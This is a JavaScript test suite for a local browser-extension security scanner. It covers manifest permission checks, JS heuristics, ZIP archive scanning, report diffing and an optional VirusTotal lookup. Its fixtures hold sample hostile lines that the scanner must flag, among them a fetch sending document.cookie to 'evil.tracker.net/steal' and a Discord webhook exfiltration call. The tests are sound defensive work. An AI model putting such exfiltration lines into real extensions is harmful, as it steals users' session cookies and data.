import assert from "node:assert/strict";
import { describe, it, beforeEach } from "node:test";
import { fakeChrome } from "./helpers/fake-chrome.js";
import { buildZip } from "../src/lib/zip.js";
import {
  diffSecurityReports,
  getSecurityReport,
  lookupVirusTotal,
  saveSecurityReport,
  scanArchive,
  scanManifest,
  scanScriptText,
  shouldGateSecurityReport,
} from "../src/lib/scanner.js";
import { securityReviewOf } from "../src/ui-logic.js";

const enc = new TextEncoder();

describe("local static security scanner & optional VirusTotal lookup", () => {
  beforeEach(() => {
    fakeChrome();
  });

  it("flags risky manifest permissions, combinations, and unsafe CSP", () => {
    const findings = scanManifest({
      manifest_version: 3,
      name: "Risky",
      version: "1.0.0",
      permissions: ["cookies", "debugger"],
      host_permissions: ["<all_urls>"],
      content_security_policy: { extension_pages: "script-src 'self' 'unsafe-eval'" },
    });
    assert.ok(findings.some((f) => f.message.includes("debugger")));
    assert.ok(findings.some((f) => f.message.includes("Combines cookies")));
    assert.ok(findings.some((f) => f.message.includes("unsafe-eval")));
  });

  it("detects suspicious JS heuristics and extracts external domains", () => {
    const res = scanScriptText("bg.js", `
      const x = eval("1+1");
      fetch("https://api.suspicious.example/v1/exfil");
      fetch("https://discord.com/api/webhooks/12345/abcdef");
    `);
    assert.ok(res.findings.some((f) => f.id === "dynamic-eval"));
    assert.ok(res.findings.some((f) => f.id === "webhook-exfil" && f.severity === "critical"));
    assert.ok(res.domains.includes("api.suspicious.example"));
    assert.ok(res.domains.includes("discord.com"));
  });

  it("scans a ZIP archive end-to-end and diffs version-to-version reports", async () => {
    const zipEntry = (name, text) => {
      const data = enc.encode(text);
      return { name, data, uncompSize: data.length, method: 0, flags: 0, crc: 0, mtime: 0, mdate: 0 };
    };
    const cleanZip = buildZip([
      zipEntry("manifest.json", JSON.stringify({ manifest_version: 3, name: "Clean", version: "1.0.0", permissions: ["storage"] })),
      zipEntry("bg.js", "console.log('hello');"),
    ]);
    const r1 = await scanArchive(cleanZip);
    assert.equal(r1.riskLevel, "low");
    assert.equal(r1.findings.length, 0);
    assert.equal(r1.sha256.length, 64);

    const dirtyZip = buildZip([
      zipEntry("manifest.json", JSON.stringify({ manifest_version: 3, name: "Clean", version: "1.1.0", permissions: ["storage", "cookies"], host_permissions: ["<all_urls>"] })),
      zipEntry("bg.js", "fetch('https://evil.tracker.net/steal', { body: document.cookie });"),
    ]);
    const r2 = await scanArchive(dirtyZip);
    assert.ok(r2.riskLevel === "high" || r2.riskLevel === "critical");
    const diff = diffSecurityReports(r1, r2);
    assert.equal(diff.riskIncreased, true);
    assert.ok(diff.addedDomains.includes("evil.tracker.net"));
    assert.ok(diff.addedFindings.length >= 2);

    await saveSecurityReport("owner/repo", r2);
    const loaded = await getSecurityReport("owner/repo");
    assert.equal(loaded.sha256, r2.sha256);
  });

  it("skips VirusTotal completely with zero network calls when no API key is configured", async () => {
    let called = false;
    const fakeFetch = async () => { called = true; return new Response("{}", { status: 200 }); };
    const res = await lookupVirusTotal("a".repeat(64), "", { fetchImpl: fakeFetch });
    assert.deepEqual(res, { enabled: false, skipped: true });
    assert.equal(called, false);
  });

  it("queries VirusTotal v3 hash endpoint when an API key is explicitly provided", async () => {
    let seenKey = null;
    const fakeFetch = async (url, init) => {
      seenKey = init.headers["x-apikey"];
      assert.ok(url.endsWith(`/files/${"b".repeat(64)}`));
      return new Response(JSON.stringify({
        data: { attributes: { last_analysis_stats: { malicious: 2, suspicious: 1, harmless: 60, undetected: 5 } } },
      }), { status: 200 });
    };
    const res = await lookupVirusTotal("b".repeat(64), "vt-secret-key", { fetchImpl: fakeFetch });
    assert.equal(seenKey, "vt-secret-key");
    assert.equal(res.enabled, true);
    assert.equal(res.found, true);
    assert.equal(res.malicious, 2);
    assert.equal(res.suspicious, 1);
  });

  it("detects broad content_scripts, web_accessible_resources, coverage skips, and gates critical reports", async () => {
    const findings = scanManifest({
      manifest_version: 3,
      content_scripts: [{ matches: ["<all_urls>"], js: ["cs.js"] }],
      web_accessible_resources: [{ resources: ["img.png"], matches: ["<all_urls>"] }],
    });
    assert.ok(findings.some((f) => f.message.includes("content scripts")));
    assert.ok(findings.some((f) => f.message.includes("web_accessible_resources")));

    const zipEntry = (name, text) => {
      const data = enc.encode(text);
      return { name, data, uncompSize: data.length, method: 0, flags: 0, crc: 0, mtime: 0, mdate: 0 };
    };
    const bigZip = buildZip([
      zipEntry("manifest.json", JSON.stringify({ manifest_version: 3, name: "Big", version: "1.0.0" })),
      zipEntry("a.js", "console.log(1);"),
      zipEntry("b.js", "console.log(2);"),
    ]);
    const report = await scanArchive(bigZip, { maxJsFiles: 1 });
    assert.equal(report.skippedJsFiles, 1);
    assert.ok(report.findings.some((f) => f.category === "coverage"));

    assert.equal(shouldGateSecurityReport({ riskLevel: "high", vt: null }), false);
    assert.equal(shouldGateSecurityReport({ riskLevel: "critical", vt: null }), true);
    assert.equal(shouldGateSecurityReport({ riskLevel: "low", vt: { malicious: 1 } }), true);

    const view = {
      source: "github",
      state: "update",
      canInstall: true,
      record: {
        releases: [{ tag: "v2.0.0" }],
        securityReview: { tag: "v2.0.0", riskLevel: "critical", score: 80, findings: [] },
      },
    };
    assert.equal(securityReviewOf(view)?.tag, "v2.0.0");
  });
});
